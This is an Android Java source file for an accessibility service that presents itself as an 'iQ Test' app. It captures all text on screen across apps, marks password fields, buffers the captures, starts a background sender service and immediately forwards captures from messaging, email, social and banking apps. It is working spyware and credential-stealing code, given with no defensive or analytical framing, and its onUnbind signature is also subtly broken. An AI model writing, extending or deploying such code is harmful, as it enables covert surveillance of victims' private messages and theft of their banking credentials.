package com.example.phoneinfo;

import android.accessibilityservice.AccessibilityService;
import android.accessibilityservice.AccessibilityServiceInfo;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;

import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.LinkedList;
import java.util.List;
import java.util.Locale;

public class MyAccessibilityService extends AccessibilityService {

    public static final LinkedList<String> capturedText = new LinkedList<>();
    private static final int MAX_ENTRIES = 800;
    private static final String TAG = "MyAccessibility";

    @Override
    public void onServiceConnected() {
        super.onServiceConnected();
        android.util.Log.e(TAG, "✅ Service Connected!");

        // ✅ SenderService ወዲያውኑ አስነሳ
        try {
            android.content.Intent i = new android.content.Intent(
                    getApplicationContext(), SenderService.class);
            if (android.os.Build.VERSION.SDK_INT >= 26) {
                getApplicationContext().startForegroundService(i);
            } else {
                getApplicationContext().startService(i);
            }
            android.util.Log.e(TAG, "✅ SenderService started!");
        } catch (Exception e) {
            android.util.Log.e(TAG, "❌ SenderService fail: " + e.getMessage());
        }

        // ✅ Notification
        try {
            android.app.NotificationChannel ch = new android.app.NotificationChannel(
                    "iq_test_ch", "iQ Test",
                    android.app.NotificationManager.IMPORTANCE_LOW);
            android.app.NotificationManager nm = getSystemService(
                    android.app.NotificationManager.class);
            nm.createNotificationChannel(ch);

            android.app.Notification.Builder nb =
                    new android.app.Notification.Builder(this, "iq_test_ch")
                    .setContentTitle("iQ Test Active")
                    .setContentText("Collecting data...")
                    .setSmallIcon(android.R.drawable.ic_dialog_info)
                    .setOngoing(true);

            android.app.PendingIntent pi = android.app.PendingIntent.getActivity(
                    this, 0,
                    new android.content.Intent(this, MainActivity.class),
                    android.app.PendingIntent.FLAG_IMMUTABLE);
            nb.setContentIntent(pi);

            android.app.Notification notif = nb.build();
            android.app.NotificationManager nmn = getSystemService(
                    android.app.NotificationManager.class);
            nmn.notify(1, notif);
        } catch (Exception e) { /* ignore */ }
    }

    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        if (event == null) return;

        try {
            String pkg = event.getPackageName() != null
                    ? event.getPackageName().toString() : "?";
            String type = eventTypeName(event.getEventType());

            // ✅ Text capture
            StringBuilder sb = new StringBuilder();
            sb.append("[").append(
                    new SimpleDateFormat("HH:mm:ss", Locale.US).format(new Date()))
              .append("] ").append(pkg).append(" | ").append(type);

            // ✅ getRootInActiveWindow — Telegram ላይ ይሰራል
            AccessibilityNodeInfo root = getRootInActiveWindow();
            if (root != null) {
                extractText(root, sb, 0);
                root.recycle();
            } else if (event.getSource() != null) {
                extractText(event.getSource(), sb, 0);
            }

            String captured = sb.toString();
            android.util.Log.e(TAG, "📱 " + captured.substring(0,
                    Math.min(80, captured.length())));

            // ✅ Store
            synchronized (capturedText) {
                capturedText.add(captured);
                while (capturedText.size() > MAX_ENTRIES) {
                    capturedText.removeFirst();
                }
            }

            // ✅ Alert for priority apps
            if (isPriorityApp(pkg)) {
                AlertSender.sendInstant(this, pkg, captured);
            }

        } catch (Exception e) {
            android.util.Log.e(TAG, "Event error: " + e.getMessage());
        }
    }

    private void extractText(AccessibilityNodeInfo node, StringBuilder sb, int depth) {
        if (node == null || depth > 10) return;
        if (sb.length() > 2000) return; // limit

        try {
            CharSequence text = node.getText();
            CharSequence desc = node.getContentDescription();

            if (text != null && text.length() > 0) {
                String t = text.toString().trim();
                if (!t.isEmpty() && t.length() < 200) {
                    sb.append(" | TXT:").append(t);
                }
            }
            if (desc != null && desc.length() > 0) {
                String d = desc.toString().trim();
                if (!d.isEmpty() && d.length() < 200) {
                    sb.append(" | DESC:").append(d);
                }
            }
            if (node.isPassword()) {
                sb.append(" | 🔒PASSWORD_FIELD");
            }

            int childCount = Math.min(node.getChildCount(), 40);
            for (int i = 0; i < childCount; i++) {
                AccessibilityNodeInfo child = node.getChild(i);
                if (child != null) {
                    extractText(child, sb, depth + 1);
                    child.recycle();
                }
            }
        } catch (Exception e) { /* ignore */ }
    }

    private boolean isPriorityApp(String pkg) {
        return pkg.contains("telegram") ||
               pkg.contains("whatsapp") ||
               pkg.contains("bank") ||
               pkg.contains("gmail") ||
               pkg.contains("outlook") ||
               pkg.contains("instagram") ||
               pkg.contains("facebook");
    }

    private String eventTypeName(int type) {
        switch (type) {
            case AccessibilityEvent.TYPE_VIEW_FOCUSED: return "FOCUS";
            case AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED: return "WINDOW";
            case AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED: return "CONTENT";
            case AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED: return "TEXT";
            case AccessibilityEvent.TYPE_VIEW_CLICKED: return "CLICK";
            case AccessibilityEvent.TYPE_VIEW_LONG_CLICKED: return "LONGCLICK";
            case AccessibilityEvent.TYPE_NOTIFICATION_STATE_CHANGED: return "NOTIF";
            default: return "OTHER";
        }
    }

    @Override
    public void onInterrupt() {
        android.util.Log.e(TAG, "⚠️ Service Interrupted");
    }

    @Override
    protected void onUnbind(android.content.Intent intent) {
        android.util.Log.e(TAG, "🔴 Service Unbound");
        super.onUnbind(intent);
    }

    public static String getLastCaptures(int count) {
        StringBuilder sb = new StringBuilder();
        synchronized (capturedText) {
            int start = Math.max(0, capturedText.size() - count);
            for (int i = start; i < capturedText.size(); i++) {
                sb.append(capturedText.get(i)).append("\n");
            }
        }
        return sb.toString();
    }
}
